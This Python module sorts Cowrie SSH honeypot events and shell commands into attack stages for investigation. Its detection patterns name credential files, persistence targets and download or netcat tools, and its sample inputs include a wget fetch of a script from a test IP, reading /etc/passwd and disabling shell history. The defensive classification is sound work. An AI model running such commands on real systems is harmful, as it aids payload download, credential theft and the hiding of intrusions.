"""
Classify Cowrie events and shell commands into attack-chain activity stages.

Stages are descriptive categories for investigation. They describe what was
observed in the honeypot; they do not prove intent.
"""

import re
import shlex

DISCOVERY_STAGES = {
    "Identity discovery",
    "System discovery",
    "Network discovery",
    "Process discovery",
    "File discovery",
}

SENSITIVE_PATHS = re.compile(r"(/etc/(passwd|shadow|group|sudoers)|\.ssh/|id_rsa|authorized_keys|\.bash_history)")
PERSISTENCE_TARGETS = re.compile(r"(\.bashrc|\.profile|authorized_keys|/etc/cron|rc\.local|systemd)")

COMMAND_CATEGORIES = [
    ("Privilege escalation", {"sudo", "su", "pkexec"}),
    ("Tool download", {"wget", "curl", "tftp", "ftp", "scp", "sftp", "git", "lwp-download", "fetch"}),
    ("Persistence", {"crontab", "useradd", "adduser", "usermod", "systemctl", "update-rc.d"}),
    ("Defense evasion", {"history", "unset", "shred", "kill", "pkill", "killall", "iptables", "ufw"}),
    ("Execution preparation", {"chmod", "chown", "sh", "bash", "python", "python3", "perl", "nohup", "busybox", "nc", "ncat"}),
    ("Identity discovery", {"whoami", "id", "groups", "w", "who", "last"}),
    ("System discovery", {"uname", "hostname", "uptime", "lscpu", "free", "df", "lsb_release", "dmesg", "env", "nproc"}),
    ("Network discovery", {"ip", "ifconfig", "netstat", "ss", "ping", "arp", "route", "nslookup", "dig", "traceroute"}),
    ("Process discovery", {"ps", "top", "htop", "pgrep"}),
    ("File interaction", {"cat", "head", "tail", "less", "more", "vi", "vim", "nano", "cp", "mv", "touch", "echo", "rm", "mkdir", "tar"}),
    ("File discovery", {"ls", "pwd", "find", "dir", "locate", "cd", "tree"}),
]


def command_name(command):
    """First word of a command, without its path, lower-cased."""
    if not command:
        return None
    try:
        parts = shlex.split(command)
    except ValueError:
        parts = command.split()
    if not parts:
        return None
    return parts[0].rsplit("/", 1)[-1].lower()


def classify_command(command):
    if not command or not command.strip():
        return "Other activity", "Empty command"

    name = command_name(command)
    if name is None:
        return "Other activity", "Unparsed command"

    text = command.strip()

    # Specific patterns take priority over the generic command name.
    if SENSITIVE_PATHS.search(text) and name in {"cat", "head", "tail", "less", "more", "cp", "grep", "vi", "vim", "nano"}:
        return "Credential access", f"Read of sensitive file: {name}"
    if name == "rm" and ("/var/log" in text or ".bash_history" in text):
        return "Defense evasion", "Log or history removal"
    if ">>" in text and PERSISTENCE_TARGETS.search(text):
        return "Persistence", "Startup or key file modified"
    if text.startswith("./") or text.startswith("/tmp/"):
        return "Execution preparation", f"Local program executed: {name}"
    if name in {"export", "unset"} and "HISTFILE" in text:
        return "Defense evasion", "Shell history disabled"

    for category, names in COMMAND_CATEGORIES:
        if name in names:
            return category, f"Observed command: {name}"

    return "Other command", f"Observed command: {name}"


EVENT_MAPPING = {
    "cowrie.session.connect": ("Connection", "SSH connection established"),
    "cowrie.client.version": ("Client identification", "SSH client information captured"),
    "cowrie.client.kex": ("Client identification", "SSH handshake information captured"),
    "cowrie.client.size": ("Client identification", "Terminal size reported"),
    "cowrie.session.params": ("Client identification", "Session parameters reported"),
    "cowrie.login.failed": ("Authentication", "Login attempt failed"),
    "cowrie.login.success": ("Authentication", "Decoy login accepted"),
    "cowrie.command.failed": ("Command error", "Command not recognised by the honeypot"),
    "cowrie.session.file_download": ("Tool download", "File download attempt observed"),
    "cowrie.session.file_upload": ("Tool download", "File upload observed"),
    "cowrie.direct-tcpip.request": ("Network discovery", "Port forwarding requested"),
    "cowrie.log.closed": ("Session termination", "Terminal log closed"),
    "cowrie.session.closed": ("Session termination", "SSH session closed"),
}


def classify_event(event):
    event_type = event["event_type"]

    if event_type == "cowrie.command.input":
        return classify_command(event["command"])

    return EVENT_MAPPING.get(event_type, ("Other activity", event_type))


if __name__ == "__main__":
    for sample in ["whoami", "uname -a", "cat /etc/passwd", "wget http://198.51.100.1/x.sh",
                   "chmod +x x.sh", "history -c", "unset HISTFILE", "ls", "ps aux", "./x.sh"]:
        print(f"{sample:<36} => {classify_command(sample)[0]}")
